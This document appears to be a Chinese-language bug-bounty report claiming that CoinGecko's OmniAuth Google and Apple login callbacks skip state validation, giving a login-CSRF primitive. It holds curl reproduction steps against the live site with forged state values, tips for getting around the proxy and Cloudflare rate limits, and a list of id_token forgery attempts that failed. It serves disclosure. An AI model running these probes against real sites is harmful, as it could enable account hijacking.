# CoinGecko www：OmniAuth 回调不校验 state（登录 CSRF 原语）

## 0. 结论与判据（先看这段）

- 目标：`https://www.coingecko.com`，Rails + OmniAuth，社交登录入口
  - `POST /omniauth/google_oauth2?locale=en`
  - `POST /omniauth/apple?locale=en`
  - 回调：`GET /omniauth/google_oauth2/callback`、`GET|POST /omniauth/apple/callback`
- 缺陷：回调阶段**未把 `state` 与 session 中的 `omniauth.state` 做绑定校验**。
- 判据（核心）：OmniAuth 正常配置下，state 不匹配会返回 flash
  `Could not authenticate you from <Provider> because "Csrf detected".`
  实测返回的却是 `because "Invalid credentials".`，说明请求已经穿过 state 校验、
  进入了与 Google/Apple 的授权码交换（x-runtime 77–250ms，而非 6–24ms 的快速拒绝）。
- 对照（必做）：`error=access_denied` 会如实回显 `because "Access denied".`，
  证明失败原因不是统一硬编码 `invalid_credentials`，因此上面的判据可信。
- 影响：登录 CSRF 原语。攻击者拿**自己的**授权码构造回调 URL，诱导受害者在已打开的
  会话里访问，即可让受害者会话登录为攻击者账号；若站点按 email 合并既有账号，
  可进一步冒充。后一段本次未闭环验证。

## 1. 前置条件

- 匿名访问即可，无需任何 CoinGecko 账号。
- 直连目标：`curl --noproxy '*'`（平台记录代理对 www 有周期性 TLS EOF，走代理易造成假阴性）。
- Cloudflare 前置，频率敏感：串行 ≥15s/请求；遇到 429 冷却 ≥90s。
- 触发完整影响需要验证者自己的 Google/Apple 账号授权码（本次按合规要求只用自建测试邮箱，
  未使用真实第三方账号，故"受害者登录为攻击者账号"只作为原语推断）。

## 2. 复现步骤

```bash
H='https://www.coingecko.com'
JAR=$(mktemp)
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36'
C=(curl -sS --noproxy '*' --max-time 25 -A "$UA" -b "$JAR" -c "$JAR")

# 2.1 取匿名会话 + 页面 CSRF token（发起阶段仍需要它）
"${C[@]}" "$H/accounts/csrf_meta.json"
# 200 {"param":"authenticity_token","token":"<REDACTED>"}
#   Set-Cookie: _session_id=<32hex>

TOKEN='<上一步的 token>'

# 2.2 确认入口真实挂载，并观察服务端生成的 state（64 hex）
"${C[@]}" -X POST "$H/omniauth/google_oauth2?locale=en" \
  --data-urlencode "authenticity_token=$TOKEN" -D - -o /dev/null
# 302 Location: https://accounts.google.com/o/oauth2/auth
#   ?access_type=offline&client_id=<PUBLIC_CLIENT_ID>
#   &redirect_uri=https%3A%2F%2Fwww.coingecko.com%2Fomniauth%2Fgoogle_oauth2%2Fcallback
#   &response_type=code&scope=email%20profile&state=<64hex>

"${C[@]}" -X POST "$H/omniauth/apple?locale=en" \
  --data-urlencode "authenticity_token=$TOKEN" -D - -o /dev/null
# 302 Location: https://appleid.apple.com/auth/authorize
#   ?client_id=com.coingecko.applesignin&nonce=<16>
#   &redirect_uri=https%3A%2F%2Fwww.coingecko.com%2Fomniauth%2Fapple%2Fcallback
#   &response_mode=form_post&response_type=code&scope=email%20name&state=<64hex>

# 2.3 关键：刷新会话，确保 session 内【不存在】omniauth.state
"${C[@]}" "$H/account/sign_in" -o /dev/null

# 2.4 打回调：伪造 state + 假 code
"${C[@]}" -D - -o /dev/null \
  "$H/omniauth/google_oauth2/callback?state=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef&code=c_fake"
# 302 Location: https://www.coingecko.com/account/sign_in#omniauth_failure
# x-runtime: 0.140279
# Set-Cookie: flash=%5B%5B%22alert%22%2C%22Could+not+authenticate+you+from+GoogleOauth2+because+%5Cu0026quot%3BInvalid+credentials%5Cu0026quot%3B.%22%5D%5D
#   解码后：Could not authenticate you from GoogleOauth2 because "Invalid credentials".
#   ← 若 state 校验生效应为 "Csrf detected"

# 2.5 对照：失败原因是否可信（排除统一硬编码）
"${C[@]}" -D - -o /dev/null \
  "$H/omniauth/google_oauth2/callback?state=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef&error=access_denied"
# 302 /account/sign_in#omniauth_failure
# flash: Could not authenticate you from GoogleOauth2 because "Access denied".
# x-runtime: 0.021867

# 2.6 Apple 回调同型
"${C[@]}" -D - -o /dev/null \
  "$H/omniauth/apple/callback?state=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef&code=c_fake"
# 302 /account/sign_in#omniauth_failure
# flash: Could not authenticate you from Apple because "Invalid credentials".
# x-runtime: 0.137
```

### 判据矩阵

| 请求 | HTTP | flash | 含义 |
|---|---|---|---|
| 伪 state + 假 code（Google） | 302 #omniauth_failure | `... because "Invalid credentials".` | **state 未校验**（已进 token 交换） |
| 伪 state + `error=access_denied` | 302 #omniauth_failure | `... because "Access denied".` | 失败原因可信，排除硬编码 |
| 伪 state + 假 code（Apple） | 302 #omniauth_failure | `... because "Invalid credentials".` | 同型 |
| 声称正确 state 但无 code | 302 | 无 | 快速失败 6–24ms |
| 带 code（无论 state 真假） | 302 | Invalid credentials | 耗时 77–250ms，说明真的出网交换了 |

### 时序旁证

带 `code` 的请求 `x-runtime` 77–250ms（`0.0774 / 0.1069 / 0.1219 / 0.2505`），
不带 `code` 的仅 6–24ms（`0.0061 / 0.0236`）。若 state 在本地先行校验失败，
带 code 的请求不应出现出网量级的耗时。

## 3. state 透传观察

```
POST /omniauth/google_oauth2?locale=en&state=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
  → Location 中 state=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA（原样透传）
POST /omniauth/apple?locale=en&state=AAAA... 
  → Apple 忽略该值，自行生成 64hex
```
透传本身不是漏洞，但说明发起侧对 state 内容无约束，进一步印证回调侧也未做严格比较。

## 4. 阴性/限制（避免误判与重复投入）

- **发起阶段仍有 CSRF 保护**：无 `authenticity_token` 的
  `POST /omniauth/google_oauth2` → 302 `/422`；`GET /omniauth/google_oauth2`
  → 404 `Not found. Authentication passthru.`。因此"跨站一次性构造发起+回调"的
  纯 CSRF 链条不可行；可利用面是"受害者会话内已发生的回调被替换/重放"。
- **伪造 id_token 全矩阵被拒**：`alg=none`、`HS256`（client_id 作密钥）、
  `HS256`（Apple 公钥 PEM 作 HMAC 密钥）、`RS256` 自签 + 仿 Apple `kid=8nTlO3M2Bk`、
  非 JWT —— `logged_in_user.json` 恒为 `current_user:null`，且不下发任何身份 Set-Cookie。
- **Apple form_post 的 POST 回调**：应用层 302 回自身，Location 只保留
  `code/state/user`，`id_token` 被丢弃 → 客户端 id_token 不参与校验，只走 code 交换。
  因此"未验签就信任 email/email_verified"不成立，不要按这条思路继续。
- 未使用任何真实用户的第三方账号；"按 email 接管既有账号"属推断，未验证。

## 5. 失败时的常见原因

1. 走了系统/平台代理 → 拿到 TLS EOF 或 Cloudflare 挑战页，flash 读不到。加 `--noproxy '*'`。
2. 没先 `GET /account/sign_in` 刷新会话，session 里可能残留上一步发起产生的
   `omniauth.state`，导致"看似通过"的假象（反之也可能被拒）——必须用干净会话。
3. 只看 HTTP 302 不看 flash → 302 到 `#omniauth_failure` 是失败页，判据在 flash 文案。
4. 未做 `error=access_denied` 对照 → 无法排除"统一硬编码 invalid_credentials"，
   结论不成立。
5. 请求过快被 429/挑战 → 拉长间隔并冷却后重试，确保拿到的是业务响应而不是边缘层页面。